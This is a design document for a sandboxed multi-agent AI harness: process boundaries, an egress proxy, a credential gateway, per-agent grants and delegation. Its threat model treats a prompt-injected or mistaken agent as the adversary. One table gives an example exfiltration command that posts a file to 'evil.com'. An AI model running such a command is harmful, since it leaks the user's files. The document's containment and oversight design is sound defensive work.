# Semagentic Harness — Architecture & Development Plan

*Multi-agent harness where every agent is inside a trusted boundary with its own
workspace, access, and granted capabilities. Deployable locally or remotely.*
{: .subtitle }

**Status:** design draft

**Scope:** turning the current single-process CLI into a distributable agent harness —
one installation per user, running with that user's own credentials, on their laptop or
on a host they control. Each user runs **many agents**, each with its own role,
personality and scoped access to their data. A hosted service is a later deployment
target, not a prerequisite.

---

## 1. The one idea

Today the whole engine is **one OS process**: `cli.py`, `agent.py`, `providers/`,
`tools/`, and the API keys all share memory. The model can steer `Bash`, `Bash` is
`subprocess.run`, and `subprocess.run` can read `os.environ`. There is no boundary
anywhere, so every guarantee is advisory.

![Figure 1](diagrams/03-process-boundaries.svg)

*Figure 1 — Today, everything shares one process. In the target, the work is split
across separate processes behind three different kinds of boundary.*
{: .caption }

The target splits that one process apart, and places each piece according to a single
rule:

> **Anything the model can influence goes inside the sandbox.
> Anything that decides goes outside.**

Assembling a prompt and streaming tokens is not privileged — `agent.py` and
`providers/` stay inside. Spending a credential or reaching outside the workspace *is*
privileged — those tools and every secret move outside.

### 1.1 Who we are defending against

There is exactly one tenant per installation: the user who installed it. Their agents
are not sharing a runtime with anyone else's, and their credentials never reach your
infrastructure. So the adversary is **not another customer**. It is the agent itself,
behaving badly on its owner's machine with its owner's credentials — through prompt
injection in a web page it fetched, a repo it cloned, a document it read, or simply a
confident mistake.

This matters because **the user wants the agent in their files.** Reading and writing
the user's work is the product, not a risk to be eliminated. The job is not to prevent
file access; it is to bound it, make it reversible, and stop the contents leaving.

| Failure mode | What it looks like | Control |
|---|---|---|
| **Scope creep** | agent reads `~/.ssh`, `~/Documents`, or a sibling project it was never pointed at | the sandbox mounts **only** the folder the user chose |
| **Exfiltration** | agent reads files it *is* allowed to read, then POSTs them somewhere | default-deny egress proxy (§1.3, §4.4) |
| **Destructive writes** | agent overwrites or deletes work while doing what it was asked | approval on mutations **plus** a reversible workspace (§8, Stage 5) |
| **Lateral reach** | the research agent pivots into the bookkeeping agent's folder, credentials or session | per-agent scoping and sandbox-to-sandbox isolation (§1.5) |

The fourth exists because one user runs several agents (§1.5). They all belong to the
same person, so this is not about malice between them — it is blast-radius containment.
If a web page injects the research agent, the damage should stop at that agent's grants.

The third one deserves emphasis because "deny writes" is not an available answer — the
user asked for writes. The answer is to make every write **reviewable and revertible**:
keep the workspace under a snapshot or a git-backed overlay so each agent turn is a diff
the user can inspect and roll back. That turns a destructive mistake from a disaster
into an annoyance, which is the realistic goal.

### 1.2 Two classes of tool

`tools/` does **not** move to the gateway wholesale. Sorting it is the decision that
makes the rest of the design fall into place.

| Class | Tools | Runs | Why |
|---|---|---|---|
| **Workspace** | `Read` `Write` `Edit` `Ls` `Glob` `Grep` `Bash` | **inside** the sandbox | act only on the user's mounted folder; need no credentials. The sandbox boundary is what contains them |
| **Credentialed** | `WebFetch` `WebSearch` and every future SaaS tool | **outside**, in the gateway | spend a secret or reach data beyond the workspace |

`Bash` staying inside is not a concession — it is the point. The agent needs a real
shell in the user's project, and running it in the gateway would mean the *gateway*
executes model-authored shell commands, which is strictly worse. Confine it with the
sandbox, not with an RPC.

### 1.3 Two enforcers, two questions

This is why the tool gateway and the egress proxy are separate things rather than one
thing. They catch different events, and neither can catch the other's.

| | Tool gateway | Egress proxy |
|---|---|---|
| Question | *may I use this capability?* | *may this leave?* |
| Sees | requests the agent chose to make | every socket the sandbox opens |
| Example | `gdrive_read("Q3 budget")` — checks the grant, mints a short-lived token, returns text | `Bash: curl -X POST evil.com -d @notes.txt` — destination not on the allowlist, dropped |
| Blind to | anything the agent does without asking | intent — it sees a destination, not a purpose |

Note that the `curl` example never reaches the gateway at all: `Bash` runs inside the
sandbox, so that request is not a tool call, just a process opening a socket. The proxy
is the only thing standing in front of it. Equally, the proxy cannot tell an authorised
read from an unauthorised one — both are HTTPS to an allowlisted host.

> The gateway controls what the agent can **ask for**.
> The proxy controls what can **leave**.

A well-behaved agent only ever meets the gateway. A prompt-injected one stops asking and
starts opening sockets — that is when the proxy is the only thing left.

The same reasoning applies to the LLM call itself: `providers/` makes its own HTTPS
request, which is not a tool call and has no natural path through the gateway. It goes
out through the proxy, which injects the API key (§4.4).

### 1.4 Three boundaries, three guarantees

| Boundary | Mechanism | What it buys | Cost |
|---|---|---|---|
| **Process** | separate PID, separate uid | agent cannot read gateway memory or env → **the user's keys are safe** | ~none |
| **Sandbox** | namespaces (runc) — or kernel (gVisor/Kata) if you want more | agent cannot leave the mounted workspace, read the rest of the disk, or ptrace the gateway | moderate |
| **Machine** | network | lets the same install run on a remote host | deployment work |

**Most of the security win is at the process boundary, not the container.** A separate
uid already puts `ANTHROPIC_API_KEY` out of reach of `Bash`. That means the refactor
(Stage 1) and the containerization (Stage 3) are independent projects, and the cheaper
one buys more.

**Kernel-level isolation is optional here.** gVisor and Firecracker exist to defend one
customer from another. With one tenant per install, an ordinary container is a
defensible boundary between the user and their own agent. Keep `runtime=` configurable
so a security-conscious customer can turn on gVisor, but do not make nested
virtualization a deployment requirement — see §5.3.

### 1.5 The agent is the unit of capability

A user does not deploy *an* agent. They deploy several — a research analyst, a code
reviewer, a bookkeeper — each with its own role, personality and responsibility, and
each needing a different slice of their data and a different set of powers. The
bookkeeper has no business in the code repo; the code reviewer has no business with the
bank statements.

So **the grant boundary is the agent, not the install.** Everything the boundaries in
§1.4 enforce is parameterised per agent:

| Capability | Declared in `agent.yaml` | Enforced by |
|---|---|---|
| Which folders, and read-only or read-write | `workspace:` | bind mounts on that agent's sandbox (§7.3) |
| Which tools | `tools:` | in-sandbox registry + gateway allowlist |
| Which destinations it may reach | `egress:` | proxy ACL keyed on that sandbox's address |
| Which of the user's accounts it may spend | `credentials:` | the broker, keyed on agent identity (§4.5) |
| How much CPU, memory, wall-clock | `limits:` | container limits |

Three things make this real rather than aspirational:

1. **One sandbox per agent session**, carrying only that agent's mounts. Two agents
   running at once are two containers, not two threads.
2. **Sandboxes must not reach each other.** `--internal` blocks the route to the
   internet but leaves containers on the same bridge able to talk to one another. Give
   each agent its own network, or disable inter-container communication
   (`--opt com.docker.network.bridge.enable_icc=false`). This is easy to miss and
   quietly undoes per-agent scoping.
3. **The gateway authorizes on agent identity**, not just session identity. The user may
   hold one Google account while granting the research agent read-only Drive and the
   assistant send-mail — the broker must be able to tell them apart.

**On overlapping mounts.** Two agents pointed at the same folder is legitimate and
common. Two agents pointed at overlapping folders *by accident* is a silent scope leak —
have the supervisor detect the overlap and say so at start time rather than at incident
time.

### 1.6 Collaboration without shared trust — designed now, built later

Agents will eventually need to work together. This is the feature that makes
"multi-agent" mean something, and it is also the shortest path to undoing everything
above. It is therefore **designed now and built last**.

The distinction worth owning: in the common frameworks, multi-agent means several
prompts sharing one process, one memory space, one set of credentials and one
filesystem. An agent poisoned by a document it read can corrupt its collaborators
directly. Here, collaborators are separate sandboxes, and what passes between them is
**data, not authority**.

**A worked example.** The researcher is writing a Q3 summary and needs a revenue figure
that lives in `~/finance` — a folder it cannot read. The bookkeeper can read it. Here is
the whole exchange:

![Figure 4](diagrams/04-delegation.svg)

*Figure 4 — One delegation, end to end. Authority stops at the gateway; information does
not.*
{: .caption }

1. The researcher calls `delegate("bookkeeper", "what was Q3 revenue?")`. This is an
   ordinary tool call to the gateway — the same path as any other credentialed tool.
2. The gateway checks that the researcher holds `delegate:bookkeeper`, then addresses
   the bookkeeper **in the bookkeeper's own sandbox, under the bookkeeper's own grants**.
   Nothing about the caller travels with the request except the question and an
   attribution.
3. The bookkeeper reads `~/finance` — its own mount, which it was always allowed to
   read. It never learns what the researcher can or cannot see.
4. It returns a figure to the gateway, which audits the exchange.
5. The gateway hands the figure back to the researcher.

At no point do the two sandboxes touch. The dashed path along the bottom of Figure 4 is
blocked by the per-agent network isolation from §1.5 — which is precisely why a "just
let them open a socket to each other" shortcut would dismantle this.

**Four rules the design must not violate:**

1. **Delegation is a capability**, declared like any other:
   `tools: [delegate:bookkeeper]`. Absent that grant, an agent cannot address another.
2. **The delegate runs in its own sandbox under its own grants.** Never in the caller's
   container, never with the caller's mounts.
3. **The caller never inherits the callee's scope.** Asking the bookkeeper to act does
   not give the researcher the bookkeeper's credentials or folders.
4. **Every message routes through the gateway**, so it is authorized, attributed and
   audited. No direct sandbox-to-sandbox path (§1.5, rule 2) — the network isolation
   that makes this possible is exactly what a "just let them talk" shortcut would remove.

**The hard problem, stated honestly.** Rules 1-4 stop *privilege* crossing the boundary
but not *information*. Look at step 5 again: the researcher now holds a number that came
out of a file it is not permitted to open. It did not gain access to `~/finance` — it
gained a fact from `~/finance`, which for many purposes is the part that mattered. Ask
enough questions and delegation becomes a read primitive for a folder you were never
granted.

That is the confused-deputy problem. It is inherent to delegation rather than a bug to be
fixed, and no arrangement of rules 1-4 removes it. The available responses are:

- treat a `delegate:` grant as an explicit, user-visible acknowledgement that information
  may flow from callee to caller — the honest default
- constrain what a delegate may return (a number, a boolean, a summary) rather than
  arbitrary content
- require approval on delegation results the first time a given pair is used

Pick one deliberately and document it, because the user's mental model will otherwise be
"these agents are isolated," which delegation quietly makes untrue.

**What to build now (Stages 3-5), at no extra cost:**

- agent identity already travels in the session token — keep it there
- grants are already keyed on `agent_id` — the delegate grant is one more entry
- reserve the `delegate:<agent-id>` namespace in the spec schema, and have the policy
  compiler parse it and reject it as unimplemented

**What to defer (Stage 8):** the message transport, result marshalling, cycle detection
for `A -> B -> A`, and budget accounting across a delegation chain so one request cannot
fan out into a hundred sandboxes.

The cost of designing it now is a reserved keyword and a rejected grant. The cost of
retrofitting it later is that the first delegation becomes the first privilege
escalation.

---

## 2. Component inventory

Mapping the target architecture onto the repo as it stands.

| Component | Process | Status in repo | Notes |
|---|---|---|---|
| Client (REPL/UI) | client | <span class="st-part">◐</span> `cli.py` | works, but in-process — no seam |
| Agent spec | — | <span class="st-part">◐</span> `config.py` + `prompts.py` + `AGENTS.md` | no `base` image, no egress list |
| Supervisor / launcher | client | <span class="st-none">○</span> none | no container lifecycle anywhere |
| Credential storage | gateway | <span class="st-part">◐</span> OS keychain | works, but the gateway still runs in-process today |
| Policy (tool grants) | config | <span class="st-part">◐</span> `permissions`, `allowed_tools` | right idea, wrong address space |
| **Agent loop** | sandbox | <span class="st-done">●</span> `agent.py` | streaming, dispatch, loop-breaking, compaction |
| **Provider adapters** | sandbox | <span class="st-done">●</span> `providers/` | three backends behind one event type |
| **Workspace tools** | sandbox | <span class="st-done">●</span> `tools/` Read/Write/Edit/Ls/Glob/Grep/Bash | already in the right place — they need a real boundary around them |
| **Credentialed tools** | gateway | <span class="st-done">●</span> `tools/search.py`, `tools/web.py` | built, but on the wrong side of the boundary |
| Workspace confinement | sandbox | <span class="st-part">◐</span> `sandbox.py` | see §2.2 |
| Reversible writes | sandbox | <span class="st-none">○</span> none | no snapshot, no undo |
| Egress control | proxy | <span class="st-none">○</span> none | `Bash`, `WebFetch`, `WebSearch` go straight out |

<span class="st-done">●</span> built  ·  <span class="st-part">◐</span> partial  ·  <span class="st-none">○</span> missing

![Figure 2](diagrams/02-repo-mapping.svg)

*Figure 2 — The semagentic repo placed on the target architecture.*
{: .caption }

### 2.1 What is already right

The agent loop, the provider abstraction, and the workspace tools are the parts with no
off-the-shelf substitute, and they are done. The provider layer in particular is the
pattern the rest of the design copies: an abstract base, concrete implementations,
selection by config (§5.1). Nothing below asks you to rewrite them.

### 2.2 `sandbox.py` is a path check, not a sandbox

It resolves a path and asserts `relative_to(root)`. That is correct and useful for
`Read/Write/Edit/Ls/Glob/Grep`. It does **not** apply to:

- `BashTool` — `subprocess.run` with an arbitrary command string. `cwd` is set to the
  root, but nothing prevents absolute paths, `cd ..`, `curl`, or `pip install`.
- `WebFetchTool` / `WebSearchTool` — direct outbound HTTP.

**Action:** rename it `workspace_paths.py`. The current name invites the belief that
isolation exists. Keep the check — it is still a useful guardrail against accidents —
but stop calling it a sandbox.

---

## 3. Process topology

### 3.1 Five processes

```
Process 1  client               thin UI; no keys, no tools, no Docker access
Process 2  supervisor           starts, reaps and tracks sandboxes
Process 3  tool gateway         credentialed tools + the user's secrets
Process 4  egress proxy         squid/envoy — configuration, not code

Process 5  agent runtime        agent.py + providers/ + workspace tools
                                ← ONE PER RUNNING AGENT
```

With one tenant there is no scheduling, no quota arithmetic and no tenant lookup, so the
supervisor is a few hundred lines that start a container and reap it. It is nonetheless
a **separate process from the client**, always, on both laptop and server: the client
speaks HTTP to it and never touches Docker. Folding it into the client would save one
container and cost the local/remote parity the whole seam exists for (§5.2).

![Figure 3](diagrams/01-reference-architecture.svg)

*Figure 3 — Reference architecture and the flows between components.*
{: .caption }

Only process 5 is per-session, and there is one of it **per running agent** — a user
with three agents working at once has three sandboxes, each with its own mounts, network
and grants (§1.5). The other four processes are long-lived for the life of the install
and shared by every agent, which is why the gateway must distinguish agents by identity
rather than assuming one caller.

Two properties to read off Figures 1 and 3:

- **The machine boundary is optional** (Figure 1, dashed). In local mode every process
  runs on the same laptop. The process topology does not change — only the address each
  is reached at. That is the portability guarantee.
- **The streaming session is the one deliberate hole.** It connects the client straight
  to the agent runtime, crossing all three boundaries, so the supervisor stays out of
  the hot path. It carries conversation data only, authenticated by `SESSION_TOKEN` —
  never credentials or control commands.

### 3.2 Local mode — the default

Everything on the user's machine. Loopback transport, no TLS, no auth.

```
user's laptop
├── client                     (terminal or desktop UI)
├── supervisor      :8080      (localhost only)
├── tool gateway    :8081      (localhost only, separate uid)
├── squid           :3128
└── docker container           agent runtime
                               network=sandbox-net (--internal)
                               mount: only the folder the user chose
```

### 3.3 Remote mode — same install, different host

The user runs the same software on a machine they control — a home server, a VM, their
company's box. **The process topology is identical.** Only the machine assignment and
the transport change.

```
user's laptop                   user's own host
└── client         ────TLS────► supervisor
                                tool gateway   (their credentials)
                                squid
                                agent runtime  (container per session)
```

Note this is still one tenant. A hosted multi-customer service would add tenant
identity, per-tenant secret namespacing and stronger kernel isolation — deliberately out
of scope, and cleanly additive if you ever want it.

### 3.4 Two lifetimes, two mechanisms

Everything in this system has one of exactly two lifetimes, and each gets a different
deployment mechanism. Getting this split right is what makes local and remote the same
system rather than two systems.

| | **Install-lifetime** | **Session-lifetime** |
|---|---|---|
| What | squid, gateway, supervisor | one sandbox per running agent |
| How many | exactly one of each | zero to many, changing constantly |
| Who creates it | the packaging layer, at boot or app launch | the supervisor, at runtime |
| Described by | a **declarative manifest** (Compose) | **imperative** Docker API calls (§7.3) |
| Changes when | you ship a new version | the user starts or stops an agent |

So: **the fixed group is a Compose project; the dynamic group is code.** Trying to
express sandboxes in the manifest fails immediately — you do not know how many there
will be or what they mount. Trying to start the fixed group imperatively means
reimplementing dependency ordering, restart policy and health checks that Compose
already does.

#### The fixed group as a manifest

```yaml
# compose.yaml — identical local and remote
services:
  squid:
    image: semagentic/proxy:${VERSION}
    healthcheck: { test: ["CMD","squidclient","-h","localhost","mgr:info"], interval: 5s }
    networks: [control]

  gateway:
    image: semagentic/gateway:${VERSION}
    healthcheck: { test: ["CMD","curl","-fsS","http://localhost:8081/healthz"], interval: 5s }
    depends_on:
      squid: { condition: service_healthy }      # gateway egresses through it
    networks: [control]

  supervisor:
    image: semagentic/supervisor:${VERSION}
    depends_on:                                   # ← the startup graph, declared
      squid:   { condition: service_healthy }
      gateway: { condition: service_healthy }
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock:ro   # see the warning below
    networks: [control]

networks:
  control: {}
```

`depends_on` + `condition: service_healthy` **is** the startup sequence. You do not write
it as a script; you declare it, and the same declaration runs on a laptop and on a
server. That is the answer to "how do I replicate the inter-process relationships across
the machine boundary" — you do not replicate them, you ship the file that defines them.

#### The rule that makes the two identical

Address services by their **Compose DNS name**, never `localhost` and never an IP:

```bash
GATEWAY_URL=http://gateway:8081
HTTPS_PROXY=http://squid:3128
```

These strings are correct unchanged on both machines. The moment one of them becomes
`http://127.0.0.1:8081`, you have created a local/remote divergence that will show up as
a mysterious failure in Stage 7. Sandboxes are attached to their own per-agent network
*plus* the `control` network, which is how they resolve those names while still being
unable to reach each other (§1.5).

#### The one real privilege

The supervisor needs the Docker socket to create sandboxes, and a mounted Docker socket
is effectively root on the host. Two mitigations, in order of preference:

- Put a **socket proxy** in front of it that permits only `create`, `start`, `stop` and
  `inspect` on containers carrying your label — this is a small, well-understood
  component
- Or run the supervisor natively on the host rather than in a container, so the socket
  is never exposed to anything else

Whichever you choose, this is the most privileged component in the design. It should be
the smallest, and it should never parse model output.

### 3.5 Session lifetime

A sandbox lives as long as one agent session, and is created imperatively.

![Figure 5](diagrams/05-lifecycle.svg)
{: .caption }

*Figure 5 — Startup dependencies and the strict reverse on teardown.*
{: .caption }

**Session startup** — everything here is the supervisor calling the Docker API, after
Compose has already guaranteed squid and the gateway are healthy:

1. **Per-agent network**, created first so the subnet is known.
2. **Proxy ACL** written against *that subnet*, not a container IP. Keying on IP is a
   chicken-and-egg trap: you cannot know the address until the container exists, and by
   then it can already send packets.
3. **Policy compiled, token minted, session registered at the gateway.** Registration
   must complete **before** the container starts, or the agent's first tool call reaches
   a gateway that has never heard of the session and is correctly rejected — a race that
   presents as a permissions bug.
4. **Workspace snapshot**, so the revert path from §1.1 has a baseline.
5. **Container started**, attached to its own network plus `control`. It handshakes with
   the gateway — token, protocol version — and the client attaches to the stream.

Steps 2 and 3 are the only ones with a hard ordering constraint against step 5.

**Shutdown, in strict reverse:**

1. **Drain.** Let the in-flight tool call finish; a half-applied edit is worse than a
   slow exit.
2. **Revoke the session token** at the gateway. Do this *before* the kill, not after. If
   the stop fails or the container is wedged, a surviving process must not still hold a
   working credential.
3. **SIGTERM, grace period, SIGKILL.** The runtime flushes its transcript on SIGTERM.
4. **Finalize the workspace snapshot** so the turn's diff is reviewable, and drop the
   agent's proxy ACL entry.
5. **Close the audit record.** Keep the per-agent network; it belongs to the agent, not
   the session.

### 3.6 When the orderly path doesn't happen

Processes die badly, so the ordering above is the happy path and not the mechanism you
rely on. The mechanism is a **lease**: every session has a TTL, the runtime heartbeats to
the gateway to renew it, and an expired lease means the gateway revokes the token and the
supervisor reaps the container. One rule covers every failure below.

| What fails | Consequence | Recovery |
|---|---|---|
| Client crashes | sandbox orphaned, still burning tokens and holding mounts | lease expires → reaped |
| Supervisor crashes | containers orphaned | label every container with install and session id; **reconcile on next start** — adopt what is known, reap what is not |
| Gateway restarts | in-flight tool calls fail | persist the session registry to disk so sessions survive; the agent sees a recoverable tool error |
| Proxy restarts | sandbox loses egress briefly | requests fail as tool errors; no state to recover |
| Host reboots | everything gone | reconcile on start; snapshots on disk make the last turn reviewable |

Two habits make this cheap: **label everything you create** with the install id and
session id, and **reconcile on start** rather than trusting that last shutdown was clean.
Together they mean a crash costs a stale container until the next launch, not a leak.

---

## 4. Key management

### 4.1 The rules

> A secret's blast radius is exactly the set of processes that can read it.

> Your infrastructure never sees a user credential.

The first decides where secrets live inside the install. The second is a property worth
designing for now and saying out loud in your docs — for on-prem and privacy-sensitive
buyers it is a feature, and it is much easier to claim credibly if it was true from the
start.

### 4.2 Secret classes

All of these belong to the user, not to you.

| Secret | Needed by | Loaded by | Never seen by | Storage (local) | Storage (remote) |
|---|---|---|---|---|---|
| LLM API keys (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`) | egress proxy | proxy process (later), supervisor only as a temporary stopgap | agent runtime, client | OS keychain → proxy env | the user's own secret store |
| Search keys (`TAVILY_API_KEY`, `BRAVE_*`, `SERPAPI_*`) | tool gateway | gateway process | agent runtime, client | OS keychain → gateway | same |
| SaaS OAuth tokens (Drive, Slack…) | tool gateway | gateway process | agent runtime, client | OS keychain, encrypted at rest | same |
| Session token | client + agent runtime | — | minted per session, TTL ≤ session | same |

**Credentials are held per user but granted per agent.** The keychain entry belongs to
the install; `spec.credentials` decides which agents may cause it to be spent, and with
what scope. One Drive account can back a read-only grant for the research agent and a
read-write grant for the assistant — the gateway resolves this from agent identity
before it mints anything (§4.5).

**Use the OS keychain, not `.env`.** macOS Keychain, Windows Credential Manager, and
libsecret on Linux all give you per-user encryption at rest for free, and none of them
are readable by a stray `cat`. The CLI should not read long-lived secrets at all.
The supervisor may load them as a temporary stopgap until the proxy and gateway own
their respective secret stores.

### 4.3 The sandbox environment — complete list

The agent runtime's environment contains exactly this and nothing else:

```bash
SESSION_ID=...            # opaque, single session
GATEWAY_URL=http://gateway:8081
HTTPS_PROXY=http://squid:3128
SESSION_TOKEN=...         # short TTL, scoped to SESSION_ID
```

No provider keys. No SaaS tokens. If `Bash` dumps the whole environment, nothing of
value leaves. **Explicitly do not** use `--env-file` or pass the host environment into
the container; that is the single most common way this design gets undone.

### 4.4 LLM keys: inject at the proxy

The agent runtime must call the LLM, but must not hold the key. Two options:

**(a) Proxy header injection — recommended.** The agent sends the request with no
`Authorization` header. Squid/Envoy matches `api.anthropic.com` and injects the key on
the way out. The proxy process is the one that loads the LLM key from the secret store;
the runtime never sees it and the CLI should not either.

- `providers/` barely changes — it already routes through `HTTPS_PROXY`
- the key exists only in the proxy's process
- one place to rotate, one place to see spend

**(b) Route inference through the gateway** as another RPC. More control at the cost of
latency and a second streaming hop. Not worth it for a single-tenant install.

The proxy must terminate TLS to inject headers — it is a MITM proxy for allowlisted
hosts. That is acceptable *because* the destination list is explicit, and because the
proxy and the user are the same trust domain.

### 4.5 SaaS credentials: mint, don't mount

```python
def mint(agent_id: str, tool: str, ttl: int = 300):
    grant = policy.credential_grant(agent_id, tool)     # from spec.credentials
    if grant is None:
        raise Forbidden(f"{agent_id} has no grant for {tool}")

    long_lived = keychain.read(f"semagentic/{grant.account}")   # stays in this process
    return exchange_for_scoped_token(long_lived,
                                     scope=grant.scope,          # e.g. drive.readonly
                                     ttl=ttl)
```

The long-lived credential is read inside the gateway, exchanged for a narrow short-lived
token, and used immediately for one call. Nothing durable ever crosses the sandbox
boundary.

---

## 5. Local vs remote: what actually differs

### 5.1 Code

The whole point of the seam is that this list is short.

| Concern | Local | Remote | How |
|---|---|---|---|
| Sandbox backend | `DockerBackend` | `RemoteDockerBackend` / `FirecrackerBackend` | `Backend` ABC — same shape as `providers/` |
| Transport | `http://localhost` | TLS + a token the user configures | config + middleware |
| Secret store | OS keychain | the user's own store | `SecretStore` ABC |
| Sandbox network | `docker network --internal` | same, on their host | infra config |
| Isolation runtime | `runtime="runc"` | `"runc"`, or `"runsc"` if they want | one string |

**Unchanged across both:** `agent.py`, `providers/`, both halves of `tools/`, gateway
authorization logic, the agent-spec schema, and the wire protocol. If a change to
support remote touches any of those files, a concern has leaked across the seam — treat
it as a design bug.

Use the pattern already proven in `providers/`:

```python
class Backend(ABC):
    @abstractmethod
    def start(self, session: Session) -> SandboxHandle: ...
    @abstractmethod
    def stop(self, handle: SandboxHandle) -> None: ...
    @abstractmethod
    def health(self, handle: SandboxHandle) -> Health: ...

BACKENDS = {"docker": DockerBackend, "remote": RemoteDockerBackend}
backend = BACKENDS[cfg.backend](cfg)      # mirrors build_provider()
```

### 5.2 Deploying the same group on both sides

Because the fixed group is a Compose project (§3.4), "deploy remotely" means: put the
same `compose.yaml` on the host, supply a different `.env`, and start it. The client is
the only thing that stays on the laptop.

![Figure 6](diagrams/06-deployment-parity.svg)
{: .caption }

*Figure 6 — One manifest, two deployments. Only the env file differs.*
{: .caption }

**What is byte-identical:** the compose file, the service names, the DNS names the
sandbox uses, the image tags, the per-agent network scheme, the policy format, and every
line of application code.

**What the env file changes — the complete list:**

| Variable | Local | Remote |
|---|---|---|
| `BIND_ADDR` | `127.0.0.1` | `0.0.0.0` behind TLS |
| `PUBLIC_URL` | `http://localhost:8080` | `https://agents.their-domain` |
| `SECRET_STORE` | `keychain` | `systemd-creds` / KMS (§5.3) |
| `SANDBOX_RUNTIME` | `runc` | `runc`, or `runsc` if they want |
| `LEASE_TTL` | short — the client is right there | longer — tolerate a laptop lid closing |

**What starts it:**

- **Local:** the desktop app runs `docker compose up -d` on launch and leaves the group
  running.
- **Remote:** a systemd unit does the same at boot, with `Restart=always`. The group must
  come up with no client present — which is already true, because nothing in the manifest
  refers to the client.

```ini
# /etc/systemd/system/semagentic.service
[Service]
WorkingDirectory=/opt/semagentic
ExecStart=/usr/bin/docker compose up
ExecStop=/usr/bin/docker compose down
Restart=always
[Install]
WantedBy=multi-user.target
```

That is the whole deployment mechanism. There is no second implementation of the
dependency graph, because the graph lives in `depends_on` and travels with the file.

#### The one thing that genuinely differs: who owns liveness

Locally the client and the supervisor sit on the same machine, so a dead client is
observable immediately. Remotely a network partition is indistinguishable from a crash,
and both are normal. Three consequences worth designing for now rather than discovering
in Stage 7:

- **Heartbeats stop being optional.** Locally you could get away with noticing the
  client exited. Remotely the lease *is* the liveness model, so build it in Stage 3 even
  though it only earns its keep in Stage 7 — retrofitting a liveness model into a
  running system is miserable.
- **Disconnect-tolerance becomes a feature, not a failure.** A long-running agent should
  keep working while the user closes their laptop. That means the session registry
  outlives the connection and the event stream is resumable — the client reattaches and
  asks for everything after event *N*. Decide the reconnect window; it is the lease TTL
  in disguise.
- **Approval round-trips need an answer for "nobody is attached."** The gateway asks the
  client to approve a mutation (§7.5). With no client connected, the choice is queue the
  request until someone reattaches, or fail closed. Fail closed is the safer default;
  queueing is the better product. Pick per tool, not globally.

### 5.3 Deployment requirements

**Local**

- Docker or Podman — Docker Desktop **not** required (§6)
- Windows: WSL2 enabled; macOS: nothing extra; Linux: nothing extra
- ~8 GB RAM; no inbound ports; no TLS; no accounts

**Remote (the user's own host)**

- The same container runtime, plus TLS between client and host
- **A headless secret store.** There is no login keychain on a server, and this catches
  people out. The options are the host's own store (systemd credentials, a cloud KMS the
  user owns), or an operator-supplied passphrase entered once at service start and held
  in memory. Whichever you pick, the gateway and proxy must fail to start rather than
  run without secrets — a proxy with no LLM key silently breaks every agent.
- **No nested virtualization requirement.** This is the payoff of dropping
  multi-tenancy: `runc` on an ordinary VM is sufficient, so any $5 cloud box or home
  server works. Firecracker/Kata would demand bare-metal instances; keep that as an
  opt-in for customers who ask, not a baseline.
- A registry the user can pull from — or ship images as files for air-gapped installs

---

## 6. Packaging and distribution

Because every user runs their own instance, **installation is your product surface**,
not an implementation detail. This section is as important as the security ones.

### 6.1 One image, three delivery forms

Build a single multi-arch Linux OCI image and deliver it three ways:

```bash
docker buildx build --platform linux/amd64,linux/arm64 -t semagentic/runtime:1.4 --push .
```

| Host | Delivery | VM layer |
|---|---|---|
| **Linux** | pull the image, run under Docker/Podman | none needed |
| **Windows** | `docker export` → `wsl --import` as a private distro | WSL2, built into Windows |
| **macOS 26 + Apple Silicon** | Apple's `container` — a lightweight VM per container | Virtualization.framework |
| **macOS, older/Intel** | Colima or Podman Desktop | Virtualization.framework |

Multi-arch from day one is nearly free; retrofitting it after a compiled dependency has
landed in your base image is a bad week.

### 6.2 Do not require Docker Desktop

It is a licensed product for larger companies, so "install Docker Desktop first" turns
onboarding into a procurement ticket — the most common reason an on-prem rollout stalls.
You do not need it: WSL2 and Virtualization.framework ship with the OS, and
`wsl --import` takes the rootfs straight out of your OCI image. Your installer should
set this up, not a README.

### 6.3 Isolation quality varies by host

| Host | Boundary between agent and the rest of the machine |
|---|---|
| Linux, Docker | namespaces + cgroups; one shared kernel |
| Windows, WSL2 | one shared WSL2 kernel for everything, itself inside a Hyper-V VM |
| macOS 26, `container` | a separate lightweight VM per container — the strongest of the three |

Design assuming the weakest, and state the difference in your docs. A user running on
Windows should not be told they have VM-grade isolation between two agents.

### 6.4 Versioning

Users run old versions indefinitely, so the processes need a compatibility
contract:

- Version the wire protocol between client, gateway and runtime explicitly; refuse to
  start on a mismatch with a clear message rather than failing subtly
- Pin the runtime image tag to the app version — never `:latest`
- Treat the agent-spec schema as public API; additive changes only

### 6.5 Support without observability

You cannot read a user's logs. Ship a `semagentic diagnose` command that writes one
redacted file: versions of every process, backend and runtime in use, container
inspect output, proxy allowlist, last N tool calls with arguments elided, and the
result of a self-test that starts a sandbox and runs one tool. Redaction must be
verified by a test — a diagnostics bundle that leaks a key is worse than no bundle.

---

## 7. Pseudo-code

### 7.1 Agent spec — authored by users

One file per agent. The user has several; this is the bookkeeper's neighbour.

```yaml
id: priya                       # stable — audit trail and credential grants key on this
name: "Priya, research analyst"
persona: |
  You are meticulous. You always cite sources.
base: research-v3               # from YOUR catalog — users don't write Dockerfiles

tools: [Read, Grep, WebSearch, WebFetch]

workspace:                      # the ONLY folders mounted, with per-path mode
  - { path: ~/projects/q3,  mode: rw }
  - { path: ~/reference,    mode: ro }

credentials: [drive:readonly]   # the gateway will mint nothing else for this agent
egress: [api.anthropic.com, "*.wikipedia.org"]
limits: { memory: 2g, timeout: 30m }
```

Contrast the bookkeeper: `workspace: [~/finance]`, `credentials: [quickbooks:rw]`,
`egress: [api.anthropic.com, quickbooks.com]`, and no `WebFetch` at all. Neither agent
can see the other's folders, spend the other's credentials, or reach the other's hosts —
and neither grant is a superset of the other.

Users author id, persona, tool grants, workspace paths and modes, credential grants,
egress, and a base image **name**. You author and maintain the images; arbitrary user
Dockerfiles means running a build farm and auditing supply chains.

### 7.2 Supervisor — starting a session

```python
def start_session(spec: AgentSpec) -> Session:
    validate(spec)                                    # schema + every path exists
    warn_on_overlap(spec, running_agents())           # §1.5 — silent scope leak

    session = Session(id=uuid4(), agent_id=spec.id, spec=spec,
                      token=mint_session_token(spec.id))   # token carries agent identity
    policy.write(session.id, compile_policy(spec))    # local file, not a service
    handle = backend.start(session)
    return session.with_handle(handle)
```

### 7.3 Backend — the local implementation

```python
class DockerBackend(Backend):
    def start(self, session) -> SandboxHandle:
        c = docker.from_env().containers.run(
            image        = image_for(session.spec.base),
            detach       = True,
            network      = net_for(session.agent_id),   # per-agent, --internal
            mem_limit    = session.spec.limits.memory,
            nano_cpus    = 2_000_000_000,
